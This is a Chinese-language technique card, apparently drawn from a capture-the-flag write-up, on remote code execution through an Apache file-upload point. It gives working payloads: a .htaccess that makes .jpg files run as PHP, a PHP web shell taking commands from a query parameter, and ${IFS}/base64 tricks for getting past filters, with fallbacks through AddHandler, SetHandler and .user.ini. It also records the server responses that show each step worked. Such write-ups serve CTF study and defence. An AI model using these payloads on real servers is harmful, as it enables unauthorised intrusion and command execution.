---
id: htaccess-addtype-upload-jpg-as-php
name: 上传 .htaccess 用 AddType 让 .jpg 被当 PHP 解析（Apache 上传点 RCE）
description: Apache 上传点里 `.htaccess` 返回 403（存在但禁读）时，上传 `AddType application/x-httpd-php .jpg` 让同目录 `.jpg` 被当 PHP 执行，配合不含 `<?` 的代码块完成 RCE。
tags: [web, harvested]
stage: search
domain: [web]
phase: expert
source: harvested
imported_at: 2026-12-02
---

# 上传 .htaccess 用 AddType 让 .jpg 被当 PHP 解析（Apache 上传点 RCE）

## 触发信号
- 上传点扩展名黑名单只校验**最后一段**（`x.php.jpg` 能过扩展名关），但 `.jpg` 回读得到源码原文 → 缺的是「让 `.jpg` 被 PHP 解析」这一步。
- 上传目录里 `.htaccess` 返回 **403 而非 404** → 文件存在但被 Apache 禁止读取，说明该目录允许 `.htaccess` 生效（`AllowOverride` 非 None）。
- 后端是 Apache（`Server: Apache/2.x`），且上传目录可写、可单文件回读（目录列表 403 但 `/upload/x.jpg` 200）。
- 内容过滤只 ban `<?`（见另一张卡），所以 `.htaccess` 内容里不能出现 `<?`——`AddType` 指令天然不含，正好通过。

## 步骤
1. **确认 `.htaccess` 可写**：上传文件名为 `.htaccess`（以点开头的文件名常被扩展名检查直接跳过，因为 `pathinfo` 取不到扩展名），内容：
   ```
   AddType application/x-httpd-php .jpg
   ```
   回显 `upload successful: /upload/.htaccess` 即落地成功。
2. **确认它真的生效**：上传 `s1.jpg`，内容用不含 `<?` 的 PHP 代码块（PHP 5.x 的 `<script language="php">system('ls');</script>`），然后 `GET /upload/s1.jpg`。
   - 返回**目录列表**（而不是源码原文）→ `AddType` 生效，`.jpg` 已被当 PHP 执行。
   - 仍返回源码原文 → `.htaccess` 没生效（`AllowOverride None`、或该目录被 `Options -Includes` 之类限制），换 `.user.ini` 的 `auto_prepend_file` 路线。
3. **升级为可控 shell**：把 payload 换成 `<script language="php">system($_GET[0]);</script>`，之后所有命令走 `?0=<cmd>`，不必反复重传文件。
4. **定位并读 flag**：`?0=ls -la /` 看根目录（flag 文件名常不含 `flag` 字样，如 `/this_is_flag`）；`?0=cat /this_is_flag`。命令含引号/特殊字符时用 `?0=base64 /this_is_flag` 或 `?0=cat${IFS}/this_is_flag` 规避。
5. **多入口对比**：若同一应用有反代入口和后端直连入口，两个都试——`.htaccess` 是否生效取决于**实际处理请求的那个 Apache**，反代层可能不读它。

## 证据
- `POST /` 上传 `.htaccess`（内容 `AddType application/x-httpd-php .jpg`）→ `upload successful: /upload/.htaccess`。
- 上传 `s1.jpg`（`<script language="php">system('ls');</script>`）后 `GET /upload/s1.jpg` → 返回上传目录文件列表，证明 `.jpg` 被 PHP 执行。
- `GET /upload/s3.jpg?0=ls -la /` → 列出根目录，含 `-rw-r--r-- 1 root root 43 ... this_is_flag`。
- 反证：未上传 `.htaccess` 前，同一 `x.jpg` 回读得到的是 `<== system('ls');?>` 源码原文 → 解析确实由 `.htaccess` 引入。

## 坑
- **`.htaccess` 的 403 是强信号**：403 说明文件存在且被 Apache 保护（`<Files ".ht*">` 默认规则），404 才是「目录不读 `.htaccess`」。先看这个状态码再决定走不走这条路。
- **`AddType` 与 `AddHandler` 不等价**：`AddType application/x-httpd-php .jpg` 依赖 PHP 模块已注册该 MIME handler；若服务器用 `SetHandler`/FPM 的 `ProxyPassMatch` 按扩展名分发，`AddType` 可能无效，此时改试 `AddHandler application/x-httpd-php .jpg` 或 `SetHandler application/x-httpd-php`。
- **`.htaccess` 内容也会过内容过滤**：若过滤 ban 了 `php` 字样，`AddType application/x-httpd-php` 会被拦；可改用 `AddType application/x-httpd-php5 .jpg` 或 `SetHandler` 变体，或干脆走 `.user.ini`（`auto_prepend_file` 不含 `php`）。
- **`.user.ini` 的 `auto_prepend_file` 用绝对路径更稳**：相对路径按「被请求脚本所在目录」解析，容易踩空；先用 `ls` 拿到 web 根（如 `/var/www/html`）再写绝对路径。
- **别只在一个入口上判死**：反代入口（openresty/nginx）不读 `.htaccess`，只有后端 Apache 直连入口才会生效；两个入口的响应要分开记录。
- 上传目录列表 403 不代表不能读单文件，`/upload/<name>` 直接 GET 即可。
